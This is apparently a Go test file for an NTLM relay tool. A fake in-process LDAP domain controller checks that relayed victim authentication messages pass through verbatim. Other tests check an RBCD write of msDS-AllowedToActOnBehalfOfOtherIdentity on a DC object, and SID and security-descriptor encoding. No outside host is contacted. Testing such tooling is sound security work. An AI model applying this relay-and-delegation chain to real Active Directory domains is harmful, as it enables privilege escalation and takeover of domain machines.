package relay

import (
	"bufio"
	"bytes"
	"encoding/binary"
	"net"
	"testing"
)

// fakeLDAPServer is an in-process LDAP DC that speaks just enough of the SASL
// GSS-SPNEGO bind + modify handshake to drive an LDAPTarget end-to-end. It runs
// on one side of a net.Pipe.
type fakeLDAPServer struct {
	t          *testing.T
	challenge  []byte // the Type-2 challenge to hand back
	failBind   bool   // reject the second bind
	failModify bool   // reject the modify
	gotType1   []byte
	gotType3   []byte
	gotModify  []byte // raw modifyRequest content (object + changes)
}

func (s *fakeLDAPServer) serve(conn net.Conn) {
	defer conn.Close()
	br := bufio.NewReader(conn)

	// Bind #1: extract Type-1, reply saslBindInProgress + SPNEGO(Type-2).
	id1, op, content, err := readLDAPMessage(br)
	if err != nil || op != tagBindRequest {
		s.t.Errorf("bind#1 read: op=0x%02x err=%v", op, err)
		return
	}
	s.gotType1 = extractBindNTLM(s.t, content)
	conn.Write(buildFakeBindResponse(id1, ldapResultSaslBindInProgress,
		spnegoNegTokenResp(spnegoAcceptIncomplete, true, s.challenge)))

	// Bind #2: extract Type-3, reply success (or failure).
	id2, op, content, err := readLDAPMessage(br)
	if err != nil || op != tagBindRequest {
		s.t.Errorf("bind#2 read: op=0x%02x err=%v", op, err)
		return
	}
	s.gotType3 = extractBindNTLM(s.t, content)
	if s.failBind {
		conn.Write(buildFakeBindResponse(id2, 49, nil)) // invalidCredentials
		return
	}
	conn.Write(buildFakeBindResponse(id2, ldapResultSuccess, nil))

	// Optional modifyRequest.
	id3, op, mcontent, err := readLDAPMessage(br)
	if err != nil {
		return // no modify sent (bind-only relay) — fine
	}
	if op != tagModifyRequest {
		s.t.Errorf("expected modifyRequest, got 0x%02x", op)
		return
	}
	s.gotModify = mcontent
	code := ldapResultSuccess
	if s.failModify {
		code = 50 // insufficientAccessRights
	}
	conn.Write(buildFakeModifyResponse(id3, code))
}

// extractBindNTLM pulls the SASL credentials OCTET STRING out of a bindRequest
// (version, name, [3]{mechanism, credentials}) and unwraps the NTLM blob from
// the SPNEGO token it carries.
func extractBindNTLM(t *testing.T, bindContent []byte) []byte {
	t.Helper()
	// Walk version INTEGER, name OCTET STRING, then the [3] SASL element.
	rest := bindContent
	var sasl []byte
	for len(rest) > 0 {
		tag, content, r, err := readTLV(rest)
		if err != nil {
			t.Fatalf("walk bindRequest: %v", err)
		}
		if tag == tagSaslAuth {
			sasl = content
			break
		}
		rest = r
	}
	if sasl == nil {
		t.Fatal("bindRequest has no [3] SASL authentication")
	}
	// SASL: mechanism OCTET STRING, credentials OCTET STRING (the SPNEGO token).
	_, _, afterMech, err := readTLV(sasl)
	if err != nil {
		t.Fatalf("SASL mechanism: %v", err)
	}
	_, creds, _, err := readTLV(afterMech)
	if err != nil {
		t.Fatalf("SASL credentials: %v", err)
	}
	ntlm, err := spnegoExtractNTLM(creds)
	if err != nil {
		t.Fatalf("extract NTLM from SASL credentials: %v", err)
	}
	return ntlm
}

func buildFakeBindResponse(msgID, code int, serverSaslCreds []byte) []byte {
	body := concat(berEnum(code), berOctet(nil), berOctet(nil)) // resultCode, matchedDN, diag
	if serverSaslCreds != nil {
		body = append(body, derTLV(tagServerSaslResp, serverSaslCreds)...)
	}
	op := derTLV(tagBindResponse, body)
	return derTLV(0x30, append(berInt(msgID), op...))
}

func buildFakeModifyResponse(msgID, code int) []byte {
	body := concat(berEnum(code), berOctet(nil), berOctet(nil))
	op := derTLV(tagModifyResponse, body)
	return derTLV(0x30, append(berInt(msgID), op...))
}

// driveLDAP runs a full relay against a fakeLDAPServer over net.Pipe and returns
// the server (for assertions) plus any error from Negotiate/Authenticate.
func driveLDAP(t *testing.T, srv *fakeLDAPServer, opts ...LDAPTargetOption) error {
	t.Helper()
	cli, server := net.Pipe()
	go srv.serve(server)

	base := []LDAPTargetOption{WithLDAPDialer(func() (net.Conn, error) { return cli, nil })}
	tgt, err := NewLDAPTarget("ldap://dc.corp.local", append(base, opts...)...)
	if err != nil {
		t.Fatalf("NewLDAPTarget: %v", err)
	}
	defer tgt.Close()

	type1 := buildNTLM(MsgNegotiate, nil)
	type2, err := tgt.Negotiate(type1)
	if err != nil {
		return err
	}
	if mt, _ := MessageType(type2); mt != MsgChallenge {
		t.Fatalf("relayed token is not a CHALLENGE (type %d)", mt)
	}
	if !bytes.Equal(srv.gotType1, type1) {
		t.Fatal("DC did not receive the victim's Type-1 verbatim")
	}
	type3 := buildNTLM(MsgAuthenticate, nil)
	if err := tgt.Authenticate(type3); err != nil {
		return err
	}
	if !bytes.Equal(srv.gotType3, type3) {
		t.Fatal("DC did not receive the victim's Type-3 verbatim")
	}
	return nil
}

func TestLDAPRelayBindOnly(t *testing.T) {
	srv := &fakeLDAPServer{t: t, challenge: []byte("NTLMSSP\x00\x02\x00\x00\x00chalXY")}
	if err := driveLDAP(t, srv); err != nil {
		t.Fatalf("bind-only relay: %v", err)
	}
	if srv.gotModify != nil {
		t.Fatal("bind-only relay should not send a modifyRequest")
	}
}

func TestLDAPRelayRBCD(t *testing.T) {
	srv := &fakeLDAPServer{t: t, challenge: []byte("NTLMSSP\x00\x02\x00\x00\x00chalXY")}
	action, err := NewRBCDAction("CN=DC01,OU=Domain Controllers,DC=corp,DC=local", "S-1-5-21-1-2-3-1104")
	if err != nil {
		t.Fatalf("NewRBCDAction: %v", err)
	}
	if err := driveLDAP(t, srv, WithLDAPAction(action)); err != nil {
		t.Fatalf("RBCD relay: %v", err)
	}
	if srv.gotModify == nil {
		t.Fatal("RBCD relay did not send a modifyRequest")
	}
	// The modify must target the object DN and the RBCD attribute.
	if !bytes.Contains(srv.gotModify, []byte("CN=DC01,OU=Domain Controllers,DC=corp,DC=local")) {
		t.Fatal("modifyRequest missing target DN")
	}
	if !bytes.Contains(srv.gotModify, []byte("msDS-AllowedToActOnBehalfOfOtherIdentity")) {
		t.Fatal("modifyRequest missing RBCD attribute")
	}
}

func TestLDAPRelayRejectedBind(t *testing.T) {
	srv := &fakeLDAPServer{t: t, challenge: []byte("NTLMSSP\x00\x02\x00\x00\x00chalXY"), failBind: true}
	err := driveLDAP(t, srv)
	if err == nil {
		t.Fatal("expected error on rejected bind")
	}
}

func TestLDAPRelayModifyDenied(t *testing.T) {
	srv := &fakeLDAPServer{t: t, challenge: []byte("NTLMSSP\x00\x02\x00\x00\x00chalXY"), failModify: true}
	action, _ := NewRBCDAction("CN=DC01,DC=corp,DC=local", "S-1-5-21-1-2-3-1104")
	err := driveLDAP(t, srv, WithLDAPAction(action))
	if err == nil {
		t.Fatal("expected error when the DC denies the RBCD write")
	}
}

func TestEncodeSID(t *testing.T) {
	// S-1-5-32-544 (BUILTIN\Administrators): rev=1, count=2, auth=5,
	// subauths 32 and 544 little-endian.
	got, err := encodeSID("S-1-5-32-544")
	if err != nil {
		t.Fatalf("encodeSID: %v", err)
	}
	want := []byte{
		0x01, 0x02, // revision, subauth count
		0x00, 0x00, 0x00, 0x00, 0x00, 0x05, // authority = 5 (big-endian)
		0x20, 0x00, 0x00, 0x00, // 32 LE
		0x20, 0x02, 0x00, 0x00, // 544 LE
	}
	if !bytes.Equal(got, want) {
		t.Fatalf("encodeSID = %x, want %x", got, want)
	}
	if _, err := encodeSID("garbage"); err == nil {
		t.Fatal("expected error on bad SID")
	}
}

func TestBuildRBCDDescriptor(t *testing.T) {
	sd, err := buildRBCDDescriptor("S-1-5-21-1-2-3-1104")
	if err != nil {
		t.Fatalf("buildRBCDDescriptor: %v", err)
	}
	if sd[0] != 0x01 {
		t.Fatalf("SD revision = 0x%02x, want 0x01", sd[0])
	}
	control := binary.LittleEndian.Uint16(sd[2:4])
	if control&seSelfRelative == 0 || control&seDACLPresent == 0 {
		t.Fatalf("SD control = 0x%04x, missing self-relative|dacl-present", control)
	}
	offOwner := binary.LittleEndian.Uint32(sd[4:8])
	offDacl := binary.LittleEndian.Uint32(sd[16:20])
	if offOwner != 20 {
		t.Fatalf("OffsetOwner = %d, want 20", offOwner)
	}
	if int(offDacl) >= len(sd) || offDacl <= offOwner {
		t.Fatalf("OffsetDacl = %d out of range (len %d)", offDacl, len(sd))
	}
	// The DACL must carry the trustee SID (grant target).
	trustee, _ := encodeSID("S-1-5-21-1-2-3-1104")
	if !bytes.Contains(sd[offDacl:], trustee) {
		t.Fatal("DACL does not contain the allowed SID")
	}
	// ACL revision byte at the DACL offset.
	if sd[offDacl] != 0x02 {
		t.Fatalf("ACL revision = 0x%02x, want 0x02", sd[offDacl])
	}
}
